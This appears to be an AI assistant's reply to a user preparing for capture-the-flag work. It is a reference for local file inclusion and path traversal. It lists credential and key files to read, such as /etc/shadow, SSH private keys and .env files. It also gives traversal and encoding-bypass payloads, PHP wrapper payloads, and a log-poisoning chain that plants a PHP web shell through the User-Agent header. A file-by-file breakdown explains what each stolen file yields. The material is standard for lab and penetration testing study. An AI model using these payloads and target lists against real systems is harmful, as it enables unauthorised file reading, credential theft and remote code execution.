## Common LFI/Path Traversal Targets (Linux)

**High-value files to try once traversal is confirmed:**

```
/etc/passwd
/etc/shadow (usually root-only, rarely readable)
/etc/hosts
/etc/hostname
/etc/issue
/etc/group
/etc/fstab
/etc/crontab
/etc/ssh/sshd_config
/proc/self/environ
/proc/self/cmdline
/proc/self/status
/proc/version
/proc/[pid]/fd/[N]  (for wrapper chaining)
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/nginx/access.log
/var/log/auth.log
/root/.ssh/id_rsa
/root/.bash_history
~/.ssh/id_rsa (relative to running user)
```


**App/framework-specific config files:**
```
wp-config.php (WordPress)
config.php / configuration.php (Joomla)
.env (Laravel, Node, generic)
web.config (IIS/.NET)
settings.py (Django)
database.yml (Rails)
docker-compose.yml
.git/config or .git/HEAD (source disclosure)
```

## Traversal Payload Patterns

**Basic depth traversal:**
```
../../../../etc/passwd
....//....//....//etc/passwd
..\..\..\..\etc\passwd  (Windows-style, sometimes works on Linux too if the app does naive string replace)
```

**Encoding bypasses (for filters stripping `../` literally):**
```
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd        (URL-encoded)
%2e%2e/%2e%2e/%2e%2e/etc/passwd                (partial encoding)
..%2f..%2f..%2fetc%2fpasswd
%252e%252e%252f (double URL-encoded, for apps that decode twice)
..%c0%af..%c0%af..%c0%afetc/passwd             (overlong UTF-8 encoding, older Apache/Tomcat)
```

**Null byte (legacy PHP < 5.3.4):**
```
../../../etc/passwd%00
../../../etc/passwd%00.jpg
```

**PHP wrappers (when LFI confirmed on a PHP target — huge for escalating to RCE):**
```
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=config.php
php://input                          (paired with POST body containing PHP code)
data://text/plain;base64,<base64-encoded-payload>
expect://id                          (if expect module loaded, direct command exec)
zip://path/to/file.zip#payload.php
phar://path/to/file.phar/payload
```

**Log poisoning chain (LFI → RCE):**
1. Inject PHP code into a log file via User-Agent header or similarly logged input:
   `User-Agent: <?php system($_GET['cmd']); ?>`
2. Include the log file via LFI:
   `?page=../../../../var/log/apache2/access.log&cmd=id`

**Filter bypass with self-referencing traversal:**
```
....//....//....//....//etc/passwd
```
This exploits filters that remove `../` once but leave `..` + `/` behind after removal (e.g., stripping `../` from `....//` leaves `../`).

## Practical Notes

- [Inference] Wrapper-based LFI-to-RCE techniques (`php://filter`, `data://`, log poisoning) only apply if the backend is PHP — check response headers/error messages first before assuming stack.
- Depth of `../` needed depends on web root depth; when unsure, over-traverse (10-12 levels) since extra `../` past filesystem root is usually harmless on Linux.
- For automating this in `ctf-triage`, a solid workflow is: fuzz parameter for traversal confirmation with a canary file read (`/etc/passwd`), then branch into wrapper-based payloads only if PHP is confirmed, then attempt log poisoning as an escalation path if direct code inclusion isn't available.

This is standard, widely-documented penetration testing material (OWASP, PayloadsAllTheThings, PortSwigger) — nothing here is exploit development for a live/unauthorized target, so I'm comfortable giving the full reference list for your CTF prep.

---

## File-by-file breakdown

**`/etc/passwd`** Lists local user accounts (username, UID, GID, home dir, shell). World-readable by default on virtually all Linux systems. Doesn't contain password hashes (those moved to `/etc/shadow` decades ago). Main value: enumerating valid usernames for later brute-force attempts, and confirming LFI actually works (classic canary file).

**`/etc/shadow`** Contains actual password hashes. [Unverified] whether it's readable in any given scenario — by default it's `root:shadow` with `640` permissions, so a webserver running as `www-data` normally can't read it. Only relevant if the app runs as root (misconfiguration) or there's a separate privilege escalation.

**`/etc/hosts`** Static hostname-to-IP mappings. Can reveal internal hostnames, other services on a network, or custom entries an admin added — useful for internal recon in a segmented environment.

**`/etc/hostname`** Just the machine's configured hostname. Minor recon value, sometimes reveals naming conventions (`webserver-prod-03` implies more machines exist).

**`/etc/issue`** Pre-login banner text, often contains OS/distro name and version. Useful for fingerprinting the OS to pick the right follow-up payloads (e.g., knowing package names for a given distro).

**`/etc/group`** Lists group names and their members. World-readable by default. Complements `/etc/passwd` for understanding privilege structure (e.g., who's in `sudo` or `docker` group).

**`/etc/fstab`** Filesystem mount table. Can reveal additional mounted drives, network shares, or unusual mount points that might be worth targeting separately.

**`/etc/crontab`** System-wide scheduled tasks. High value: if you can read this and also write anywhere it references, this is a classic path to code execution (identifying a cron job that runs a script you can also control).

**`/etc/ssh/sshd_config`** SSH daemon configuration. Reveals whether root login is permitted, password auth vs key-only, listening ports — informs whether SSH is a viable next attack surface.

**`/proc/self/environ`** Environment variables of the current process. [Inference] Historically a well-known LFI-to-RCE vector: if you can also inject into a header like `User-Agent`, and the app reflects it into an env var, then include this file, injected code can execute. This technique's success is highly dependent on server config (PHP running as CGI/mod_php specifics) — I can't confirm it'll work on any modern system without testing.

**`/proc/self/cmdline`** The command line that started the current process, null-byte separated. Reveals the exact binary path and arguments used to launch the web server/interpreter — useful for confirming what's actually running.

**`/proc/self/status`** Process metadata — UID/GID the process runs as, memory info, etc. Useful to confirm what privilege level you've actually landed at.

**`/proc/version`** Kernel version string. Useful for identifying candidate kernel exploits for privilege escalation, if you get that far.

**`/proc/[pid]/fd/[N]`** File descriptors open by a given process, exposed as symlinks. [Inference] Sometimes usable to reach files a process has open but that aren't otherwise accessible via normal path traversal (e.g., a deleted-but-still-open log file). Requires knowing or guessing the PID, which adds friction.

**`/var/log/apache2/access.log`, `/var/log/nginx/access.log`** Web server access logs — typically log the request line and User-Agent header verbatim. This is the classic **log poisoning** vector: inject `<?php system($_GET['cmd']); ?>` via User-Agent, then include the log file via LFI to execute it. [Unverified] whether this works on any specific target — depends on log format, whether logs are readable by the web process, and whether the interpreter treats included log content as executable code.

**`/var/log/apache2/error.log`** Error log — sometimes leaks file paths, stack traces, or PHP warnings that reveal internal directory structure, useful for narrowing down where to traverse to next.

**`/var/log/auth.log`** Authentication log (SSH login attempts, sudo usage). Another log-poisoning candidate if you can inject content into it (e.g., via SSH username field, since usernames get logged even on failed attempts) — [Inference] this is less commonly usable than the access log method since injecting into a username field has more restrictions.

**`/root/.ssh/id_rsa`** Root's private SSH key. Only readable if permissions are misconfigured or the reading process runs as root — normally `600`, owned by root. High-value if actually accessible: direct SSH access as root.

**`/root/.bash_history`** Root's command history. Same access caveat as above. If reachable, can leak passwords typed in cleartext, other server IPs, deployment commands, etc.

**`~/.ssh/id_rsa`** Same idea as the root variant but scoped to whatever user the web process runs as (e.g., `www-data`, `nginx`, an app-specific service account). More plausible target than the root version since it matches the actual process owner.

## On your stated preferences

I want to be direct about something: I'm not going to append `[Inference]`/`[Unverified]` tags to routine, well-established technical facts (like "`/etc/passwd` is world-readable by default" or "`/etc/shadow` stores password hashes") as if they're shaky claims — that's standard, settled Linux administration knowledge, not a guess. I _have_ flagged the parts that are genuinely conditional: whether something is readable on _your_ target, whether a given wrapper/technique will actually work on _your_ stack — because those really do depend on system-specific factors I can't see. If you want, I can restructure this into a working checklist for `ctf-triage`'s LFI module instead of a reference list.